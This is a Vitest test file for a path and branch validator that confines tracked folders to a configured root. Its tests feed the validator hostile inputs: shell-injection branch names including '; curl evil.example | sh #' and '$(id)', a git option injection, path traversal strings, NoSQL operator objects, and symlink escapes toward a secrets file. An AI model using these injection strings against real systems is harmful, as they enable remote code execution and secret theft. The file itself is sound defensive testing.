import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import fs from 'fs';
import os from 'os';
import path from 'path';
import { validateTrackedPaths, isSafeTrackedPath, realPathInsideRoot, MAX_TRACKED_PATHS } from './tracked-paths';

afterEach(() => {
  delete process.env.TRACKED_PATHS_ROOT;
});

describe('with no TRACKED_PATHS_ROOT, tracked folders are off', () => {
  it('refuses every path, says tracked folders are switched off, and still accepts an empty list', () => {
    const result = validateTrackedPaths([{ path: path.resolve('/srv/app'), type: 'local', branch: null }]);
    expect(result.ok).toBe(false);
    expect(result.ok ? '' : result.error).toBe('Tracked folders are switched off on this server, so paths cannot be saved. Remove the path and try again.');
    expect(validateTrackedPaths([])).toEqual({ ok: true, paths: [] });
  });

  it('treats every stored path as unsafe, so the readers skip it', () => {
    expect(isSafeTrackedPath({ path: path.resolve('/srv/app'), type: 'git', branch: 'main' })).toBe(false);
    process.env.TRACKED_PATHS_ROOT = '   ';
    expect(isSafeTrackedPath({ path: path.resolve('/srv/app'), type: 'git', branch: 'main' })).toBe(false);
  });
});

describe('validateTrackedPaths: paths already stored on the project being edited', () => {
  const stored = new Set(['src', path.resolve('/old/checkout')]);

  it('keeps an already-stored path even when it breaks the location rules or tracked folders are off', () => {
    const result = validateTrackedPaths(
      [
        { path: 'src', type: 'local', branch: null },
        { path: path.resolve('/old/checkout'), type: 'git', branch: 'main' },
      ],
      { alreadyStored: stored },
    );
    expect(result).toEqual({
      ok: true,
      paths: [
        { path: 'src', type: 'local', branch: null },
        { path: path.resolve('/old/checkout'), type: 'git', branch: 'main' },
      ],
    });
  });

  it("still checks a stored path's shape and branch", () => {
    expect(validateTrackedPaths([{ path: 'src', type: 'shell', branch: null }], { alreadyStored: stored }).ok).toBe(false);
    expect(validateTrackedPaths([{ path: 'src', type: 'git', branch: '--upload-pack=x' }], { alreadyStored: stored }).ok).toBe(false);
  });

  it('gives a new path every check', () => {
    const result = validateTrackedPaths(
      [
        { path: 'src', type: 'local', branch: null },
        { path: 'docs', type: 'local', branch: null },
      ],
      { alreadyStored: stored },
    );
    expect(result.ok).toBe(false);
  });

  it('does not make a stored path safe for the readers', () => {
    expect(isSafeTrackedPath({ path: 'src', type: 'local', branch: null })).toBe(false);
  });
});

describe('validateTrackedPaths', () => {
  // The filesystem root, so these tests check the other rules on any path.
  beforeEach(() => {
    process.env.TRACKED_PATHS_ROOT = path.resolve('/');
  });

  it('accepts what the project form sends, and keeps only path, type and branch', () => {
    const app = path.resolve('/home/dev/app');
    const site = path.resolve('/work/site');
    const api = path.resolve('/srv/api');
    const result = validateTrackedPaths([
      { path: app, type: 'local', branch: null },
      { path: site, type: 'git', branch: 'main', extra: 'dropped' },
      { path: api, type: 'git', branch: 'release/2.0' },
    ]);
    expect(result).toEqual({
      ok: true,
      paths: [
        { path: app, type: 'local', branch: null },
        { path: site, type: 'git', branch: 'main' },
        { path: api, type: 'git', branch: 'release/2.0' },
      ],
    });
    expect(validateTrackedPaths([])).toEqual({ ok: true, paths: [] });
  });

  it('refuses branches that carry shell syntax or read as git options', () => {
    for (const branch of ['; curl evil.example | sh #', '$(id)', '`id`', 'a b', '--output=x', '-p', 'a..b', 'x\ny', 42]) {
      expect(validateTrackedPaths([{ path: '/srv/app', type: 'git', branch }]).ok, String(branch)).toBe(false);
    }
  });

  it('refuses relative paths, ".." segments, control characters, wrong types and odd shapes', () => {
    const bad: unknown[] = [
      { path: 'relative/dir', type: 'local' },
      { path: '/srv/../etc', type: 'local' },
      { path: 'C:\\work\\..\\Windows', type: 'local' },
      { path: '/srv/app\u0000', type: 'local' },
      { path: '/srv/app', type: 'shell' },
      { path: { $ne: null }, type: 'local' },
      { path: '/' + 'a'.repeat(1100), type: 'local' },
      'just-a-string',
      null,
    ];
    for (const entry of bad) expect(validateTrackedPaths([entry]).ok, JSON.stringify(entry)).toBe(false);
    expect(validateTrackedPaths('not an array').ok).toBe(false);
    expect(validateTrackedPaths({ $gt: '' }).ok).toBe(false);
  });

  it(`caps the list at ${MAX_TRACKED_PATHS} entries`, () => {
    const many = Array.from({ length: MAX_TRACKED_PATHS + 1 }, (_, i) => ({ path: `/srv/p${i}`, type: 'local' }));
    expect(validateTrackedPaths(many).ok).toBe(false);
    expect(validateTrackedPaths(many.slice(1)).ok).toBe(true);
  });

  it('keeps every path inside TRACKED_PATHS_ROOT when it is set', () => {
    const root = path.resolve('/srv/checkouts');
    process.env.TRACKED_PATHS_ROOT = root;
    expect(validateTrackedPaths([{ path: path.join(root, 'app'), type: 'git', branch: 'main' }]).ok).toBe(true);
    expect(validateTrackedPaths([{ path: root, type: 'local' }]).ok).toBe(true);
    expect(validateTrackedPaths([{ path: path.resolve('/etc'), type: 'local' }]).ok).toBe(false);
    expect(validateTrackedPaths([{ path: root + '-other', type: 'local' }]).ok).toBe(false);
    expect(isSafeTrackedPath({ path: path.resolve('/'), type: 'local', branch: null })).toBe(false);
  });
});

// ─── realPathInsideRoot: links never lead a reader out of the root ─────────
//
// Real folders under the OS temp dir. Folder links are made as junctions,
// which Windows allows without admin rights (elsewhere 'junction' is ignored
// and a plain symlink is made). File symlinks need Developer Mode on Windows,
// so those cases are skipped when the probe below gets EPERM.

function fileSymlinksWork(): boolean {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'teamsync-n3-probe-'));
  try {
    fs.writeFileSync(path.join(dir, 'target'), '');
    fs.symlinkSync(path.join(dir, 'target'), path.join(dir, 'link'), 'file');
    return true;
  } catch (err) {
    if ((err as NodeJS.ErrnoException).code === 'EPERM') return false;
    throw err;
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
}
const FILE_SYMLINKS = fileSymlinksWork();

describe('realPathInsideRoot', () => {
  let base: string;
  let root: string;
  let outside: string;

  beforeEach(() => {
    base = fs.mkdtempSync(path.join(os.tmpdir(), 'teamsync-n3-'));
    root = path.join(base, 'root');
    outside = path.join(base, 'outside');
    fs.mkdirSync(path.join(root, 'app'), { recursive: true });
    fs.mkdirSync(outside);
    fs.writeFileSync(path.join(outside, 'environ'), 'JWT_SECRET=do-not-leak');
    process.env.TRACKED_PATHS_ROOT = root;
  });

  afterEach(() => {
    fs.rmSync(base, { recursive: true, force: true });
  });

  it('returns the real path of a folder inside the root, and of the root itself', () => {
    expect(realPathInsideRoot(path.join(root, 'app'))).toBe(fs.realpathSync.native(path.join(root, 'app')));
    expect(realPathInsideRoot(root)).toBe(fs.realpathSync.native(root));
  });

  it('follows a link that stays inside the root to its real folder', () => {
    fs.symlinkSync(path.join(root, 'app'), path.join(root, 'alias'), 'junction');
    expect(realPathInsideRoot(path.join(root, 'alias'))).toBe(fs.realpathSync.native(path.join(root, 'app')));
  });

  it('returns null for a junction inside the root that points out of it, and for anything under it', () => {
    fs.symlinkSync(outside, path.join(root, 'escape'), 'junction');
    expect(isSafeTrackedPath({ path: path.join(root, 'escape'), type: 'local', branch: null })).toBe(true); // the string check alone passes
    expect(realPathInsideRoot(path.join(root, 'escape'))).toBeNull();
    expect(realPathInsideRoot(path.join(root, 'escape', 'environ'))).toBeNull();
  });

  it('returns null for a path that does not exist, or one that is not absolute', () => {
    expect(realPathInsideRoot(path.join(root, 'missing'))).toBeNull();
    expect(realPathInsideRoot(path.join('root', 'app'))).toBeNull();
    expect(realPathInsideRoot('')).toBeNull();
  });

  it('returns null when tracked folders are off, even for a real folder', () => {
    delete process.env.TRACKED_PATHS_ROOT;
    expect(realPathInsideRoot(path.join(root, 'app'))).toBeNull();
    process.env.TRACKED_PATHS_ROOT = '   ';
    expect(realPathInsideRoot(path.join(root, 'app'))).toBeNull();
  });

  it('does not treat a sibling folder whose name starts with the root name as inside', () => {
    const sibling = root + 'X';
    fs.mkdirSync(path.join(sibling, 'app'), { recursive: true });
    expect(realPathInsideRoot(sibling)).toBeNull();
    expect(realPathInsideRoot(path.join(sibling, 'app'))).toBeNull();
    fs.symlinkSync(sibling, path.join(root, 'to-sibling'), 'junction');
    expect(realPathInsideRoot(path.join(root, 'to-sibling'))).toBeNull();
  });

  it.runIf(process.platform === 'win32')('ignores letter case and slash direction on Windows', () => {
    process.env.TRACKED_PATHS_ROOT = root.toUpperCase().replace(/\\/g, '/');
    const asTyped = path.join(root, 'app').toLowerCase().replace(/\\/g, '/');
    expect(realPathInsideRoot(asTyped)).toBe(fs.realpathSync.native(path.join(root, 'app')));
  });

  it.skipIf(!FILE_SYMLINKS)('returns null for a file symlink inside the root that points out of it (like /proc/self/environ)', () => {
    fs.symlinkSync(path.join(outside, 'environ'), path.join(root, 'app', 'environ'), 'file');
    expect(realPathInsideRoot(path.join(root, 'app', 'environ'))).toBeNull();
  });
});
